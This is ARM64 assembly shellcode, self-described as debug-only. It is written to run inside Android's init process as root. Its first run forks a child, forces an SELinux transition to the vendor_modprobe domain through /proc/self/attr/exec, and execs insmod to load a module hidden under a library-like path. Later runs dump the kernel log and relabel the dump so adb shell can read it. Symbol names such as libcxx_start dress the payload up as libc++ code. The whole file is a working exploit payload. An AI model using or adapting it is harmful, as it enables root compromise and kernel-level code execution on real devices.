    .arch armv8-a
    /* DEBUG-ONLY shellcode v5:
     *  - first init (tid 1, uid 0) invocation: create /dev/df13 mutex, fork a
     *    child that switches to u:r:vendor_modprobe:s0 and execs insmod
     *  - later invocations (orphan re-trigger): dump kernel ring buffer
     *    (klogctl READ_ALL) to /dev/kd8 and relabel it to shell_data_file so
     *    adb shell can read the module load error. */
    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data

libcxx_data:

mutex_file:
    .asciz "/dev/dfg2"
kmsgdump_file:
    .asciz "/dev/dwkm2"
dumpmark_file:
    .asciz "/dev/dwg_d2"
xattr_name:
    .asciz "security.selinux"
dump_ctx:
    .asciz "u:object_r:shell_data_file:s0"
dump_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
modprobe_ctx:
    .asciz "u:r:vendor_modprobe:s0"
modprobe_ctx_end:
exe_path:
    .asciz "/vendor/bin/insmod"
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
    .skip 32, 0
    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target - libcxx_data

    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!

    // uid == 0 ?
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return

    // tid == 1 ?
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    // try one-shot mutex: /dev/dfg2 O_CREAT|O_EXCL|O_CLOEXEC
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, dump_kmsg     // exists -> re-entry: dump kmsg

    // first invocation: clone child to run insmod (parent returns to init)
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbnz    w0, return

    // ---- child (init domain): set exec context -> execve insmod ----
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    adr     x1, modprobe_ctx
    mov     x2, #(modprobe_ctx_end - modprobe_ctx)
    mov     x8, #SYS_write
    svc     0

    sub     sp, sp, #32
    adr     x1, exe_path
    str     x1, [sp]
    adr     x1, ko_target
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    adr     x0, exe_path
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

dump_kmsg:
    create_mark dumpmark_file
    // nanosleep({1, 0}) so the module's init printks land in the ring buffer
    sub     sp, sp, #16
    mov     x0, #1
    str     x0, [sp]
    str     xzr, [sp, #8]
    mov     x0, sp
    mov     x1, xzr
    mov     x8, #101
    svc     0
    add     sp, sp, #16
    // buf = mmap(NULL, 262144, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)
    mov     x0, xzr
    mov     x1, #262144
    movl    x2, (PROT_READ|PROT_WRITE)
    mov     x3, #0x22
    mov     x4, -1
    mov     x5, xzr
    mov     x8, #SYS_mmap
    svc     0
    mov     x10, x0

    // klogctl(SYSLOG_ACTION_READ_ALL=3, buf, 262144)  [__NR_syslog = 116]
    mov     x0, #3
    mov     x1, x10
    mov     x2, #262144
    mov     x8, #116
    svc     0
    mov     x11, x0
    cmp     x11, #0
    b.le    return

    // fd = openat(AT_FDCWD, "/dev/dwkm2", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0666)
    mov     x0, -100
    adr     x1, kmsgdump_file
    movl    x2, (O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC)
    mov     x3, #0666
    mov     x8, #SYS_openat
    svc     0
    mov     x9, x0
    tbnz    w9, #31, return

    // write(fd, buf, len)
    mov     x0, x9
    mov     x1, x10
    mov     x2, x11
    mov     x8, #SYS_write
    svc     0

    // close(fd)
    mov     x0, x9
    mov     x8, #SYS_close
    svc     0

    // setxattr("/dev/dwkm2", "security.selinux", "u:object_r:shell_data_file:s0\0", len, 0)
    adr     x0, kmsgdump_file
    adr     x1, xattr_name
    adr     x2, dump_ctx
    mov     x3, #(dump_ctx_end - dump_ctx)
    mov     x4, xzr
    mov     x8, #5
    svc     0

return:
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
